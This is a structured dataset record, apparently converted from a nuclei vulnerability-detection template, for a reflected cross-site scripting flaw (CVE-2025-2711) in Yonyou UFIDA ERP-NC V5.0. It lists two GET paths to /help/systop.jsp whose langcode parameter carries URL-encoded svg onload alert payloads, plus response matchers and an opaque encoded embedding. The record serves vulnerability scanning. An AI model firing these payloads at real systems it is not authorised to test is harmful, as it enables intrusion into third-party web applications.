# Slot: 2d22f7dee2fad43d
## Domain
security/nuclei/medium

## Invariant
Yonyou UFIDA ERP-NC V5.0 - Cross-Site Scripting

## Context
tags: cve, cve2025, xss, erp-nc, ufida, yonyou, vuln
cwe: CWE-79
provenance: nuclei-templates/http/cves/2025/CVE-2025-2711.yaml

## Actions
- mimic:http_request method=GET paths=['{{BaseURL}}/help/systop.jsp?langcode=1%22%3E%3Csvg%20onload=alert(document.domain)%3E', '{{BaseURL}}/help/systop.jsp?langcode=1%22%3E%3C/script%3E%3Csvg%20onload=alert(document.domain)%3E']

## Gate
- word part=body values=['<svg onload=alert(document.domain)>.png)', 'Search.jsp'] cond=and
- word part=content_type values=['text/html'] cond=or
- status part=body values=[200] cond=or

## Embedding
5vEL8Rb6+xr0CAoBCgH7/O0JBQoPBhLu8An75/rK//r3AgkT8vIGCgkL4P0B+wT8+QEF8vEJCPoeAegKCwq/CxAJCuXrA+gC/xf5FP7Z/QL+GPcIHBL5GhgDAgQgB+YBDgT0f+32+uoWCu/rDgXy/x3f8u4B+/oB/fETBfsF+RoJE/z7AQr8DAL7AvIFCPX2/xnyHP7kAhL3+OUGD/z6Af7p8y371v4PA/n2Af3yBwELD/0H+fr6GgXy/QEOAujn9wMABgoFDucmHAgG8f3zAAcDAQ0OCfcS9BwUA/QR+JLz8/Lk8hP4/wggEvrr+xIf5/z+8O3y8w0BJwcK6QgHEtEd/P0GDQf5CQLkEPn17gr+CAsMHAoF8Ar59gPu7ugL+BPrJwD8Iur7Dwr2+PQRDgAQBv4BEwcWAgXk+fwZDZz//w7z9wfo3Qj9CQz5BB4R8AkBBwY1AfEN8hH+BAEDFAAEAgX2DvT0BusDAvEIAAbqCwQCBg8JBO7w5QT2ChHl

## Metadata
- source: marked
- severity: medium
